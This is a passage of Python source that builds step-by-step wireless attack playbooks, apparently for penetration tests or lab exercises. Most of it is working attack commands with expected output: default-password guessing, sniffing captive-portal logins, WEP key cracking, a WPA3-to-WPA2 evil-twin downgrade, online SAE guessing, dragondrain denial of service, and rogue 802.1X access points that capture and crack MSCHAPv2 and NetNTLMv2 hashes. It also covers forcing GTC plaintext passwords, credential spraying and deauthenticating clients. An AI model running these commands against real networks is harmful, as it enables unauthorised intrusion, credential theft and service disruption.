            if_fail="401 → try admin:password, root:admin, admin:1234; 404 → no panel",
            technique="A4",
        ),
        Step(
            "2.3",
            T3,
            "Read the page you reached",
            "Fetch the admin/target page and pull the flag or the interesting content.",
            ["curl -s http://<GATEWAY>/ | head -50",
             "curl -sL -b \"PHPSESSID=<COOKIE>\" http://<GATEWAY>/ | grep -o 'flag{[^}]*}'"],
            expect="HTML, a panel, or the flag",
            technique="A5",
        ),
    ]
    phases.append(Phase("P2", "What is behind the door", "Portal? default credentials? an admin panel?", door))
    phases.append(_post_phase(ctx, key_known=False))

    if ctx.hidden:
        available.add("A0")
        alts.append(
            _alt_from_steps(
                "A0",
                "Recover the hidden SSID",
                "the AP hides its SSID (shown as <length: N> in airodump)",
                [
                    Step(
                        "H.1",
                        T2,
                        "Probe for the hidden name",
                        "Send probe requests for candidate names; the AP answers only when the "
                        "name is right.",
                        [
                            f"sudo mdk4 {ctx.iface} p -t {ctx.bssid} -f {ctx.workdir}/ssids.txt"
                        ],
                        expect="Probe Response from the target AP with its real SSID",
                        if_fail="build the candidate list from the length shown by airodump (e.g. grep '^wifi-.{4}$' rockyou.txt)",
                        risk=ACTIVE,
                        technique="A0",
                    )
                ],
            )
        )
    available.add("A3")
    alts.append(
        _alt_from_steps(
            "A3",
            "Sniff the captive-portal login",
            "2.1 showed a captive portal and it uses HTTP",
            [
                Step(
                    "C.1",
                    T1,
                    "Record the portal while the form is submitted",
                    "Capture on the channel, then have a client (or you) submit the portal form "
                    "in another terminal.",
                    [f"sudo airodump-ng -c {ctx.ch} -w {ctx.workdir}/{ctx.slug}-portal {ctx.iface}"],
                    expect="the portal pcap grows while the form is submitted",
                    risk=PASSIVE,
                    technique="A3",
                ),
                Step(
                    "C.2",
                    T4,
                    "Read the POST body",
                    "The portal's login form is usually plain HTTP; the POST body contains "
                    "username=...&password=...",
                    [
                        f"tshark -r {ctx.workdir}/{ctx.slug}-portal-01.cap "
                        "-Y \"http.request.method == \\\"POST\\\"\" -T fields -e ip.src "
                        "-e http.host -e http.file_data"
                    ],
                    expect="username=...&password=...",
                    if_fail="HTTPS portal → the body is encrypted; clone the page instead",
                    technique="A3",
                ),
            ],
        )
    )
    alts.extend(_mitm_alternatives(ctx))
    available.update({"P4", "P5", "P6", "P7", "P8"})
    return phases, alts, used, available


# ---------------------------------------------------------------------------
# WEP
# ---------------------------------------------------------------------------


def _wep_branch(ctx: _Ctx) -> tuple[list[Phase], list[Alternative], set[str], set[str]]:
    used = {"B1", "B3", "B4", "B5", "P1", "P2", "P3", "C12", "R2"}
    available = {"B2"}
    phases: list[Phase] = []
    alts: list[Alternative] = []

    capture = [
        Step(
            "1.1",
            T1,
            "Record the WEP AP and watch #Data",
            "WEP is broken by collecting IVs; airodump's #Data column is the IV count. Leave it "
            "running while the next steps inject.",
            [f"sudo airodump-ng -c {ctx.ch} --bssid {ctx.bssid} -w {ctx.workdir}/{ctx.slug} {ctx.iface}"],
            expect="ENC=WEP and #Data creeping up",
            if_fail="#Data static → no client traffic; do 2.2 and 2.3 (ARP replay)",
            risk=PASSIVE,
            technique="B1",
            keep_running=True,
        )
    ]
    phases.append(Phase("P1", "Record IVs", "Collect WEP frames until the IV count is large.", capture))

    inject = [
        Step(
            "2.1",
            T2,
            "Fake authentication",
            "WEP accepts Open System auth from anyone: introduce yourself to the AP as a client.",
            [f"sudo aireplay-ng -1 3600 -q 10 -a {ctx.bssid} {ctx.iface}"],
            expect="Authentication (Open System)-1: Successful and Association successful",
            if_fail="'AP rejects the specified source MAC' → change your MAC (macchanger) or add --ignore-negative-one",
            risk=ACTIVE,
            technique="B3",
        ),
        Step(
            "2.2",
            T2,
            "ARP replay",
            "Replay ARP packets the AP emitted so it sends more data and generates fresh IVs.",
            [f"ip link show {ctx.iface}",
             f"sudo aireplay-ng --arpreplay -b {ctx.bssid} -h <YOUR_MAC> {ctx.iface}"],
            expect="'Sent ... ARP requests' and #Data rising quickly",
            if_fail="'No ARP and no IP' → force a client with a deauth (step 2.3)",
            risk=ACTIVE,
            technique="B3",
        ),
        Step(
            "2.3",
            T2,
            "If there is no ARP: nudge a client",
            "A short deauth makes a client reconnect, which usually produces an ARP to replay.",
            [f"sudo aireplay-ng --deauth 5 -a {ctx.bssid} -c {ctx.first_client} {ctx.iface}"],
            expect="the client reconnects and a new ARP appears in 2.2",
            risk=INTRUSIVE,
            technique="B3",
        ),
    ]
    phases.append(
        Phase("P2", "Force fresh IVs", "Fake auth and ARP replay so the AP talks enough.", inject)
    )

    crack = [
        Step(
            "3.1",
            T4,
            "Recover the WEP key",
            "aircrack-ng uses the IVs (FMS/PTW) to compute the 40/104-bit key.",
            [f"sudo aircrack-ng {ctx.workdir}/{ctx.slug}-01.cap"],
            expect="KEY FOUND! [ 11:BB:33:CD:55 ]",
            if_fail="'Need more IVs' → wait / inject more (2.2); 'No valid WEP keys' → wrong file or not WEP",
            technique="B4",
        )
    ]
    connect = [
        Step(
            "3.2",
            T3,
            "Write the WEP profile",
            "wpa_supplicant connects with a static WEP key: wep_key0 is the hex key without "
            "colons.",
            [
                f"cat > {ctx.conf} <<'EOF'\nnetwork={{\n    ssid=\"{ctx.ssid}\"\n    key_mgmt=NONE\n"
                "    wep_key0=<WEP_KEY>\n    wep_tx_keyidx=0\n}\nEOF"
            ],
            expect=f"{ctx.conf} created",
            technique="B5",
        ),
        Step(
            "3.3",
            T3,
            "Connect and get an address",
            "Bring the adapter up in managed mode, authenticate and take a DHCP lease.",
            [
                "sudo pkill wpa_supplicant",
                f"sudo iw dev {ctx.iface2} set type managed",
                f"sudo ip link set {ctx.iface2} up",
                f"sudo wpa_supplicant -Dnl80211 -i {ctx.iface2} -c {ctx.conf} -B",
                f"sudo dhclient {ctx.iface2} -v",
                f"ip a show {ctx.iface2}",
            ],
            expect="CTRL-EVENT-CONNECTED and an inet address",
            if_fail="wrong key → the capture did not have enough IVs; go back to the capture",
            technique="B5",
        ),
    ]
    phases.append(
        Phase(
            "P3",
            "Crack the WEP key and connect",
            "Statistical recovery from the IVs, then join the network with the key.",
            crack + connect,
        )
    )
    phases.append(_post_phase(ctx, key_known=True))

    alts.append(
        _alt_from_steps(
            "B2",
            "besside-ng: the whole WEP chain in one command",
            "you prefer one automatic tool (takes the raw interface name, e.g. wlan0 not wlan0mon)",
            [
                Step(
                    "A.1",
                    T1,
                    "Automatic fake-auth + ARP replay + crack",
                    "besside-ng handles the entire WEP attack and prints the key when it has it.",
                    [f"sudo besside-ng -c {ctx.ch} -b {ctx.bssid} {ctx.raw_iface} -v"],
                    expect="Got key for <ssid> [ <key> ] and Pwned network",
                    if_fail="no key after 10-15 min → fall back to the manual path (steps 2.1-2.3)",
                    risk=ACTIVE,
                    technique="B2",
                )
            ],
        )
    )
    return phases, alts, used, available


# ---------------------------------------------------------------------------
# WPA3
# ---------------------------------------------------------------------------


def _twin_steps(ctx: _Ctx, ids: tuple[str, str, str, str]) -> list[Step]:
    """The WPA2-twin downgrade (D2 -> C5): four steps shared by both WPA3 modes."""
    s1, s2, s3, s4 = ids
    return [
        Step(
            s1,
            T3,
            "Write a WPA2 twin profile",
            "hostapd-mana offers the same SSID but only WPA-PSK. A transition client still "
            "supports WPA2, so it will join and use its real PSK for the MIC — that is what "
            "we capture.",
            [
                f"cat > {ctx.workdir}/{ctx.slug}-rogue.conf <<'EOF'\ninterface={ctx.iface2}\n"
                f"driver=nl80211\nhw_mode={'g' if ctx.ch <= 14 else 'a'}\nchannel={ctx.ch}\n"
                f"ssid={ctx.ssid}\nmana_wpaout={ctx.workdir}/{ctx.slug}-sae.hccapx\n"
                "wpa=2\nwpa_key_mgmt=WPA-PSK\nwpa_pairwise=CCMP\nwpa_passphrase=Password123\nEOF"
            ],
            expect="profile written; the passphrase is a dud (not the real PSK)",
            technique="D2",
        ),
        Step(
            s2,
            T3,
            "Start the twin",
            "Raises the WPA2-only twin on the same channel.",
            [f"sudo hostapd-mana {ctx.workdir}/{ctx.slug}-rogue.conf"],
            expect="AP-STA-CONNECTED then AP-STA-POSSIBLE-PSK-MISMATCH",
            if_fail=f"client does not come → deauth it ({s3}); adapter must be managed",
            risk=ACTIVE,
            technique="D2",
        ),
        Step(
            s3,
            T2,
            "Push the client onto the twin",
            "Deauth the client from the real WPA3 AP so it reconnects to the twin advertising "
            "the same name.",
            [f"sudo aireplay-ng -0 10 -a {ctx.bssid} -c {ctx.first_client} {ctx.iface}"],
            expect="AP-STA-CONNECTED in the hostapd-mana window",
            if_fail="nothing after 2 min → the client is SAE-only; use the online path (D4)",
            risk=INTRUSIVE,
            technique="D2",
        ),
        Step(
            s4,
            T4,
            "Convert and crack",
            "The hccapx written by hostapd-mana holds the client's real-PSK handshake.",
            [
                f"hcxhash2cap --hccapx=\"{ctx.workdir}/{ctx.slug}-sae.hccapx\" "
                f"-c {ctx.workdir}/{ctx.slug}-aux.pcap",
                f"hcxpcapngtool -o {ctx.workdir}/{ctx.slug}-sae.hc22000 "
                f"{ctx.workdir}/{ctx.slug}-aux.pcap",
                f"hashcat -a 0 -m 22000 {ctx.workdir}/{ctx.slug}-sae.hc22000 {ctx.wordlist} --force",
                f"hashcat -m 22000 {ctx.workdir}/{ctx.slug}-sae.hc22000 --show",
            ],
            expect="...:password",
            if_fail=f"empty 22000 → incomplete handshake; repeat {s2}/{s3}",
            technique="C5",
        ),
    ]


def _wpa3_branch(ctx: _Ctx) -> tuple[list[Phase], list[Alternative], set[str], set[str]]:
    transition = ctx.transition
    base = {"D1", "D3", "C10", "C11", "C12", "P1", "P2", "P3", "P9"}
    if transition:
        used = base | {"D2", "C5"}
        available = {"D4", "C1", "C2"}
    else:
        used = base | {"D4"}
        available = {"D2", "D5"}
    phases: list[Phase] = []
    alts: list[Alternative] = []

    detect = [
        Step(
            "1.1",
            T3,
            "What does the AP really offer?",
            "iw scan shows the RSN authentication suites: 'PSK SAE' means transition mode (a "
            "WPA2 downgrade works); only 'SAE' means WPA3-only.",
            [
                f"sudo iw dev {ctx.iface2} set channel {ctx.ch}",
                f"sudo iw dev {ctx.iface2} scan | grep -A 25 {ctx.ssid_q}",
            ],
            expect="* Authentication suites: PSK SAE (transition) or SAE only",
            if_fail="nothing → wrong channel; set the channel and re-run",
            technique="D1",
        )
    ]
    phases.append(Phase("P1", "Confirm the WPA3 mode", "Transition (PSK+SAE) or SAE-only decides the path.", detect))

    if transition:
        downgrade = _twin_steps(ctx, ("2.1", "2.2", "2.3", "2.4"))
        phases.append(Phase("P2", "Downgrade to WPA2 and capture", "Trick the client into a WPA2 handshake with its real PSK.", downgrade))
    else:
        online = [
            Step(
                "2.1",
                T2,
                "Guess the password online (wacker)",
                "WPA3-only has no offline attack: every guess needs a full SAE exchange with the "
                "AP. wacker.py performs that Dragonblood-style online guess.",
                [
                    f"./wacker.py --wordlist {ctx.wordlist} --ssid {ctx.ssid} --bssid {ctx.bssid} "
                    f"--interface {ctx.iface} --freq {_freq(ctx.channel)}"
                ],
                expect="[+] Found password: ...",
                if_fail="a few thousand guesses with no hit → the password is strong; stop and report (no offline path exists for SAE-only)",
                risk=INTRUSIVE,
                technique="D4",
            )
        ]
        phases.append(Phase("P2", "Online guess (the only path)", "No offline attack exists for SAE-only.", online))
        alts.append(
            _alt_from_steps(
                "D2",
                "Indirect downgrade (only if the AP really is transition)",
                "SAE-only by the beacon, but a client might still accept WPA2 (misconfigured AP)",
                _twin_steps(ctx, ("W.1", "W.2", "W.3", "W.4")),
            )
        )

    connect = [
        Step(
            "3.1",
            T3,
            "Write the connection profile",
            "key_mgmt=SAE with PMF required (ieee80211w=2) is how wpa_supplicant joins WPA3.",
            [
                f"cat > {ctx.conf} <<'EOF'\nnetwork={{\n    ssid=\"{ctx.ssid}\"\n    psk=\"<PSK>\"\n"
                "    key_mgmt=SAE\n    ieee80211w=2\n    scan_ssid=1\n}\nEOF"
            ],
            expect=f"{ctx.conf} created",
            if_fail="'Association failed' → change ieee80211w=1 (some APs are capable-only)",
            technique="D3",
        ),
        Step(
            "3.2",
            T3,
            "Connect and get an address",
            "Bring the adapter up in managed mode, do the SAE exchange and take a DHCP lease.",
            [
                "sudo pkill wpa_supplicant",
                f"sudo iw dev {ctx.iface2} set type managed",
                f"sudo ip link set {ctx.iface2} up",
                f"sudo wpa_supplicant -Dnl80211 -i {ctx.iface2} -c {ctx.conf} -B",
                f"sudo dhclient {ctx.iface2} -v",
                f"ip a show {ctx.iface2}",
            ],
            expect="CTRL-EVENT-CONNECTED and an inet address",
            if_fail="'SAE: Password mismatch' → wrong PSK",
            technique="D3",
        ),
    ]
    phases.append(Phase("P3", "Connect", "Join the WPA3 network with the password.", connect))
    phases.append(_post_phase(ctx, key_known=True))

    if transition:
        # wacker is still an alternative, plus a plain handshake capture of the transition AP.
        alts.append(
            _alt_from_steps(
                "D4",
                "Online SAE guess (if a client never joins the twin)",
                "the twin never receives a client or the client is SAE-only",
                [
                    Step(
                        "O.1",
                        T2,
                        "Online guess with wacker",
                        "Every guess is a full SAE handshake with the AP — slow.",
                        [
                            f"./wacker.py --wordlist {ctx.wordlist} --ssid {ctx.ssid} "
                            f"--bssid {ctx.bssid} --interface {ctx.iface} --freq {_freq(ctx.channel)}"
                        ],
                        expect="[+] Found password: ...",
                        risk=INTRUSIVE,
                        technique="D4",
                    )
                ],
            )
        )
        alt_steps = [
            Step(
                "T.1",
                T1,
                "Capture the transition AP as if it were WPA2",
                "A transition AP still answers a normal handshake; record it on the channel.",
                ctx.run,
                expect="CH in the top bar; a client in the table",
                risk=PASSIVE,
                technique="C1",
                keep_running=True,
            ),
            Step(
                "T.2",
                T2,
                "Deauth a client and crack as WPA2",
                "The 4-way handshake from a transition AP can be cracked with hashcat mode 22000.",
                [
                    f"sudo aireplay-ng --deauth 10 -a {ctx.bssid} -c {ctx.first_client} {ctx.iface}",
                    f"hcxpcapngtool -o {ctx.hashfile} {ctx.workdir}/{ctx.slug}-01.cap",
                    f"hashcat -m 22000 -a 0 {ctx.hashfile} {ctx.wordlist} --force",
                ],
                expect="WPA handshake in the top bar, then ...:password",
                risk=ACTIVE,
                technique="C2",
            ),
        ]
        alts.append(
            _alt_from_steps(
                "C2", "Plain handshake capture on the transition AP", "transition AP and a client", alt_steps
            )
        )
    else:
        alts.append(
            _alt_from_steps(
                "D5",
                "dragondrain — denial of service, NOT a crack",
                "you only need to disrupt SAE (not a credential attack)",
                [
                    Step(
                        "X.1",
                        T2,
                        "Overload SAE handshakes",
                        "dragondrain floods SAE authentication; it does not recover a password.",
                        [f"sudo ./dragondrain -i {ctx.iface} -a {ctx.bssid}"],
                        expect="SAE handshakes time out; clients cannot connect",
                        risk=INTRUSIVE,
                        technique="D5",
                    )
                ],
            )
        )
    return phases, alts, used, available


# ---------------------------------------------------------------------------
# 802.1X / enterprise
# ---------------------------------------------------------------------------


def _enterprise_branch(ctx: _Ctx) -> tuple[list[Phase], list[Alternative], set[str], set[str]]:
    used = {"E1", "E14", "P1", "P2", "P3", "C12"}
    available: set[str] = set()
    phases: list[Phase] = []
    alts: list[Alternative] = []
    eap = set(ctx.eap)
    cap = ctx.cap

    detect = [
        Step(
            "1.1",
            T4,
            "Which EAP method is in use?",
            "tshark reads the EAP type from the capture: 4=MD5, 6=GTC, 13=TLS, 21=TTLS, 25=PEAP, "
            "18/23/50=SIM/AKA. The answer decides the whole path.",
            [f"tshark -r {cap} -Y \"eap\" -T fields -e eap.type | sort | uniq -c"],
            expect="a count for 25 (PEAP), 21 (TTLS), 13 (TLS), 4 (MD5) or 50/18/23 (SIM/AKA)",
            if_fail="no EAP frames → re-capture with a deauth so a client re-authenticates",
            technique="E1",
        ),
        Step(
            "1.2",
            T4,
            "Who is logging in?",
            "EAP-Response/Identity is sent in clear; usually DOMAIN\\user or an IMSI.",
            [f"tshark -r {cap} -Y \"eap.identity\" -T fields -e eap.identity | sort -u"],
            expect="DOMAIN\\username or a 15-digit IMSI",
            technique="E1",
        ),
    ]
    phases.append(Phase("P1", "Identify the 802.1X setup", "EAP method + identity.", detect))

    connect_steps: list[Step] = []

    if "md5" in eap:
        used.add("E2")
        phases.append(
            Phase(
                "P2",
                "EAP-MD5: extract and crack",
                "MD5 sends a challenge/response that can be attacked offline (hashcat 4800).",
                [
                    Step(
                        "2.1",
                        T4,
                        "Extract the MD5 challenge/response",
                        "hcxpcapngtool writes the challenge/response in hashcat's 4800 format.",
                        [f"hcxpcapngtool --eapmd5=\"{ctx.workdir}/{ctx.slug}.hc4800\" {cap}"],
                        expect="a non-empty .hc4800 file",
                        if_fail="empty → the capture only has Identity; deauth a client to capture the MD5 exchange",
                        technique="E2",
                    ),
                    Step(
                        "2.2",
                        T4,
                        "Crack it",
                        "Mode 4800 is EAP-MD5 (Response = MD5(ID || Password || Challenge)).",
                        [
                            f"hashcat -m 4800 -a 0 {ctx.workdir}/{ctx.slug}.hc4800 {ctx.wordlist} --force",
                            f"hashcat -m 4800 {ctx.workdir}/{ctx.slug}.hc4800 --show",
                        ],
                        expect="...:password",
                        technique="E2",
                    ),
                    Step(
                        "2.3",
                        T4,
                        "Alternative: eapmd5pass",
                        "Cracks the MD5 exchange straight from the pcap, no hashcat.",
                        [f"sudo eapmd5pass -r {cap} -w {ctx.wordlist}"],
                        expect="Found password: ...",
                        technique="E2",
                    ),
                ],
            )
        )
        connect_steps = _enterprise_connect(ctx, eap="MD5", phase2=None)
        phases.append(
            Phase("P3", "Connect with the password", "Join the 802.1X network.", connect_steps)
        )
    elif "gtc" in eap:
        used.add("E4")
        phases.append(
            Phase(
                "P2",
                "GTC downgrade: plaintext password",
                "Force the client to use EAP-GTC, which sends the password in clear inside the tunnel.",
                [
                    Step(
                        "2.1",
                        T3,
                        "Rogue AP negotiating GTC",
                        "eaphammer asks the client to authenticate with GTC instead of PEAP.",
                        [
                            f"cd /root/tools/eaphammer && sudo python3 ./eaphammer -i {ctx.iface2} "
                            f"--channel {ctx.ch} --auth wpa-eap --essid \"{ctx.ssid}\" --creds "
                            "--negotiate gtc-downgrade"
                        ],
                        expect="username: ... and password: <plaintext> in the log",
                        if_fail="client rejects GTC ('Legacy Nak') → use the PEAP/TTLS rogue AP (alt. E3)",
                        risk=ACTIVE,
                        technique="E4",
                    ),
                    Step(
                        "2.2",
                        T2,
                        "Push the client off the real AP",
                        "Deauth a client so it reconnects to the rogue AP.",
                        [f"sudo aireplay-ng -0 10 -a {ctx.bssid} -c {ctx.first_client} {ctx.iface}"],
                        expect="AP-STA-CONNECTED and the GTC exchange in the log",
                        risk=INTRUSIVE,
                        technique="E4",
                    ),
                ],
            )
        )
        connect_steps = _enterprise_connect(ctx, eap="PEAP", phase2="auth=MSCHAPV2")
        phases.append(Phase("P3", "Connect with the password", "Join the 802.1X network.", connect_steps))
    elif "tls" in eap:
        used.add("E6")
        phases.append(
            Phase(
                "P2",
                "EAP-TLS: relay the exchange",
                "Without the CA private key you cannot forge a client certificate; relay the "
                "client's EAP exchange to the real AP instead.",
                [
                    Step(
                        "2.1",
                        T4,
                        "Check whether the client enforces PMF / MFP",
                        "Relay needs a client that will associate with a fake AP: look at its RSN "
                        "capabilities (0x0000 = no MFP).",
                        [f"tshark -r {cap} -Y \"wlan.fc.type_subtype == 0\" -T fields "
                         "-e wlan.sa -e wlan.rsn.capabilities | sort -u"],
                        expect="a client with 0x0000 (or 0x008c, capable not required)",
                        if_fail="every client requires MFP → relay will fail; try the CA-clone path (E5)",
                        technique="E6",
                    ),
                    Step(
                        "2.2",
                        T3,
                        "Start the relay AP",
                        "berate_ap + wpa_sycophant relay the EAP exchange between the client and "
                        "the real AP, so TLS stays end-to-end and the client accepts it.",
                        [
                            f"sudo pkill hostapd; sudo pkill create_ap; sudo pkill dnsmasq\n"
                            f"sudo rm -f /tmp/create_ap.all.lock\n"
                            f"sudo ./berate_ap --eap --mana-wpe --wpa-sycophant {ctx.iface2} "
                            f"<INTERNET_IFACE> \"{ctx.ssid}\""
                        ],
                        expect="AP-STA-CONNECTED and the sycophant log says SUCCESS",
                        if_fail="lock error → rm /tmp/create_ap.all.lock and stop NetworkManager",
                        risk=ACTIVE,
                        technique="E6",
                    ),
                    Step(
                        "2.3",
                        T2,
                        "Push a client onto the relay",
                        "Deauth makes the client reconnect through the relay AP.",
                        [f"sudo aireplay-ng -0 10 -a {ctx.bssid} -c {ctx.first_client} {ctx.iface}"],
                        expect="the client authenticates end-to-end; traffic flows through you",
                        risk=INTRUSIVE,
                        technique="E6",
                    ),
                ],
            )
        )
        connect_steps = _enterprise_connect(ctx, eap="TLS")
        phases.append(Phase("P3", "Connect with the certificate", "Join with the client certificate.", connect_steps))
    elif "sim" in eap:
        used.add("E12")
        phases.append(
            Phase(
                "P2",
                "EAP-SIM/AKA: read the IMSI",
                "SIM-based 802.1X sends the IMSI in clear in EAP-Response/Identity; there is no "
                "password to crack.",
                [
                    Step(
                        "2.1",
                        T4,
                        "Read the identity",
                        "The identity is the IMSI (15 digits) plus a realm.",
                        [f"tshark -r {cap} -Y \"eap.identity\" -T fields -e eap.identity | sort -u"],
                        expect="6214070028194561@wlan.mnc007.mcc214... → IMSI = 214070028194561",
                        technique="E12",
                    ),
                    Step(
                        "2.2",
                        T4,
                        "Which SIM method is used?",
                        "18 = SIM, 23 = AKA, 50 = AKA'.",
                        [f"tshark -r {cap} -Y \"eap\" -T fields -e eap.type | sort | uniq -c"],
                        expect="a high count for 50 (AKA') or 18/23",
                        technique="E12",
                    ),
                ],
            )
        )
        phases.append(
            Phase(
                "P3", "What can be done with the IMSI", "A SIM-based network needs a SIM to join; the IMSI is the finding.",
                [
                    Step(
                        "3.1", T3, "Stop here",
                        "There is no password: joining needs a SIM card with that IMSI (or a fake "
                        "SIM/AKA AP, which is lab-only). Report the IMSI and the method.",
                        [],
                        expect="report: IMSI + EAP method",
                        technique="E12",
                    )
                ],
            )
        )
        connect_steps = []
    else:
        # PEAP / TTLS / unknown → the rogue 802.1X AP is the main path.
        used.update({"E3", "E1"})
        phases.append(
            Phase(
                "P2",
                "PEAP/TTLS: rogue 802.1X AP",
                "eaphammer impersonates the AP, captures MSCHAPv2 challenge/response and cracks it.",
                [
                    Step(
                        "2.1",
                        T3,
                        "Create the fake server certificate",
                        "A self-signed cert with the CN/O seen in the capture; clients that do not "
                        "pin the CA accept it.",
                        [
                            "cd /root/tools/eaphammer && sudo python3 ./eaphammer --cert-wizard create "
                            "--cn \"radius.lab.local\" --org \"LAB\" --country \"IR\" "
                            "--email \"server@lab.local\""
                        ],
                        expect="ca.crt, server.crt and server.key in certs/",
                        if_fail="client rejects it (unknown CA) → use a cloned CA (alt. E5) or relay (E6)",
                        technique="E3",
                    ),
                    Step(
                        "2.2",
                        T3,
                        "Start the rogue 802.1X AP",
                        "eaphammer answers the EAP exchange and logs the MSCHAPv2 challenge/response.",
                        [
                            f"cd /root/tools/eaphammer && sudo python3 ./eaphammer -i {ctx.iface2} "
                            f"--channel {ctx.ch} --auth wpa-eap --essid \"{ctx.ssid}\" --creds "
                            "--negotiate balanced"
                        ],
                        expect="AP-STA-CONNECTED, then username / challenge / response in the log",
                        if_fail="client never connects → deauth it (2.3); adapter must be managed",
                        risk=ACTIVE,
                        technique="E3",
                    ),
                    Step(
                        "2.3",
                        T2,
                        "Push the client off the real AP",
                        "Deauth one client so it reconnects to the rogue AP (same SSID).",
                        [f"sudo aireplay-ng -0 10 -a {ctx.bssid} -c {ctx.first_client} {ctx.iface}"],
                        expect="AP-STA-CONNECTED and EAP frames in the eaphammer log",
                        if_fail="client sticks to the real AP → repeat `-0 0` (broadcast) for 30s",
                        risk=INTRUSIVE,
                        technique="E3",
                    ),
                    Step(
                        "2.4",
                        T4,
                        "Collect the hash and crack it",
                        "eaphammer logs hashcat's 5500 format; hashcat cracks MSCHAPv2 offline.",
                        [
                            "cd /root/tools/eaphammer && grep hashcat logs/hostapd-eaphammer.log | "
                            f"awk '{{print $3}}' >> {ctx.workdir}/hash.5500",
                            f"cat {ctx.workdir}/hash.5500",
                            f"hashcat -a 0 -m 5500 {ctx.workdir}/hash.5500 {ctx.wordlist} --force",
                            f"hashcat -m 5500 {ctx.workdir}/hash.5500 --show",
                        ],
                        expect="...:password",
                        if_fail="empty → grep -i NETNTLM logs/hostapd-eaphammer.log and pick the right column",
                        technique="E3",
                    ),
                    Step(
                        "2.5",
                        T4,
                        "Alternative: asleap",
                        "If you have the challenge and response, asleap cracks them directly.",
                        ["asleap -C <CHALLENGE> -R <RESPONSE> -W " + ctx.wordlist],
                        expect="password: ...",
                        technique="E3",
                    ),
                ],
            )
        )
        connect_steps = _enterprise_connect(ctx, eap="PEAP", phase2="auth=MSCHAPV2")
        phases.append(Phase("P3", "Connect with the credentials", "Join the 802.1X network.", connect_steps))

    phases.append(_post_phase(ctx, key_known=False))

    # --- alternatives ----------------------------------------------------
    available.update({"E5", "E6", "E7", "E8", "E9", "E10", "E11", "E13", "E4", "E2", "E12"})
    if "E2" not in used:
        alts.append(
            _alt_from_steps(
                "E2", "EAP-MD5 (if the method turns out to be MD5)",
                "eap.type 4 in the capture",
                [
                    Step(
                        "M.1", T4, "Extract and crack EAP-MD5",
                        "hcxpcapngtool writes the challenge/response as hashcat 4800.",
                        [f"hcxpcapngtool --eapmd5=\"{ctx.workdir}/{ctx.slug}.hc4800\" {cap}",
                         f"hashcat -m 4800 -a 0 {ctx.workdir}/{ctx.slug}.hc4800 {ctx.wordlist} --force",
                         f"hashcat -m 4800 {ctx.workdir}/{ctx.slug}.hc4800 --show"],
                        expect="...:password", technique="E2",
                    )
                ],
            )
        )
    if "E4" not in used:
        alts.append(
            _alt_from_steps(
                "E4", "GTC downgrade", "PEAP/TTLS client that accepts GTC",
                [
                    Step(
                        "G.1", T3, "Force GTC (plaintext password)",
                        "eaphammer negotiates GTC so the client sends its password in clear.",
                        [f"cd /root/tools/eaphammer && sudo python3 ./eaphammer -i {ctx.iface2} "
                         f"--channel {ctx.ch} --auth wpa-eap --essid \"{ctx.ssid}\" --creds "
                         "--negotiate gtc-downgrade"],
                        expect="password: <plaintext> in the log",
                        risk=ACTIVE, technique="E4",
                    )
                ],
            )
        )
    if "E6" not in used:
        alts.append(
            _alt_from_steps(
                "E6", "EAP-TLS relay (wpa_sycophant)",
                "EAP-TLS and the client rejects a fake certificate",
                [
                    Step(
                        "RL.1", T3, "Relay the EAP exchange",
                        "berate_ap + wpa_sycophant forward the client's EAP to the real AP without "
                        "breaking TLS.",
                        [f"sudo ./berate_ap --eap --mana-wpe --wpa-sycophant {ctx.iface2} "
                         f"<INTERNET_IFACE> \"{ctx.ssid}\""],
                        expect="AP-STA-CONNECTED and SUCCESS in the sycophant log",
                        risk=ACTIVE, technique="E6",
                    )
                ],
            )
        )
    alts.append(
        _alt_from_steps(
            "E5", "EAP-TLS with a cloned CA", "you hold the organisation's CA key (ca.crt + ca.key)",
            [
                Step(
                    "CL.1", T4, "Sign a client certificate with the CA",
                    "If the CA key leaked (or was taken from the AP), sign a client cert with the "
                    "same CN the RADIUS expects.",
                    ["openssl genrsa -out " + ctx.workdir + "/client.key 2048",
                     "openssl req -config " + ctx.workdir + "/client.conf -new -key "
                     + ctx.workdir + "/client.key -out " + ctx.workdir + "/client.csr",
                     "openssl x509 -days 730 -extfile " + ctx.workdir + "/client.ext -CA "
                     + ctx.workdir + "/ca.crt -CAkey " + ctx.workdir + "/ca.key -CAcreateserial "
                     "-in " + ctx.workdir + "/client.csr -out " + ctx.workdir + "/client.crt",
                     "openssl verify -CAfile " + ctx.workdir + "/ca.crt " + ctx.workdir + "/client.crt"],
                    expect="client.crt: OK",
                    if_fail="'unable to load CA private key' → you do not have the CA key; use relay (E6)",
                    technique="E5",
                )
            ],
        )
    )
    alts.append(
        _alt_from_steps(
            "E7", "air-hammer: online credential spray", "you know a valid username and want to test passwords",
            [
                Step(
                    "AH.1", T3, "Spray passwords for one user",
                    "air-hammer authenticates against RADIUS online for each (user, password) pair.",
                    [f"cat > {ctx.workdir}/users.txt <<'EOF'\nDOMAIN\\\\user\nuser\nadministrator\nEOF",
                     f"python2 ./air-hammer.py -i {ctx.iface2} -e \"{ctx.ssid}\" "
                     f"-p {ctx.wordlist} -u {ctx.workdir}/users.txt"],
                    expect="[+] VALID CREDENTIALS: DOMAIN\\user:Password123",
                    if_fail="all FAILED → wrong username or lockout; slow down",
                    risk=INTRUSIVE, technique="E7",
                )
            ],
        )
    )
    alts.append(
        _alt_from_steps(
            "E13", "EAP_buster: which methods does the AP accept?", "you have one valid username",
            [
                Step(
                    "EB.1", T3, "Probe the accepted EAP methods",
                    "EAP_buster authenticates with a known user and reports which EAP methods the "
                    "AP answers.",
                    [f"./EAP_buster.sh \"{ctx.ssid}\" 'DOMAIN\\\\user' {ctx.iface2}"],
                    expect="a list of methods that answered",
                    technique="E13",
                )
            ],
        )
    )
    # Hostile portal / phishing (needs a client probing an absent SSID) — only listed when known.
    if ctx.probed_ssid:
        available.update({"E8", "E9", "E10", "E11"})
        phish_ssid = ctx.probed_ssid
        alts.append(
            _alt_from_steps(
                "E8", "Hostile portal (NetNTLMv2)", "a client probes an SSID that no AP serves",
                [
                    Step(
                        "HP.1", T3, "Serve the remembered SSID + Responder",
                        "eaphammer raises an open AP with the probed name and runs Responder to "
                        "capture the Windows NetNTLMv2 hash.",
                        [f"cd /root/tools/eaphammer && sudo python3 ./eaphammer --essid \"{phish_ssid}\" "
                         f"--interface {ctx.iface2} --hostile-portal"],
                        expect="AP up and Responder listening",
                        risk=ACTIVE, technique="E8",
                    ),
                    Step(
                        "HP.2", T2, "Push the victim onto it",
                        "Deauth the client from the real AP so it joins the familiar name.",
                        [f"sudo aireplay-ng --ignore-negative-one -0 0 -a {ctx.bssid} -c {ctx.first_client} {ctx.iface}"],
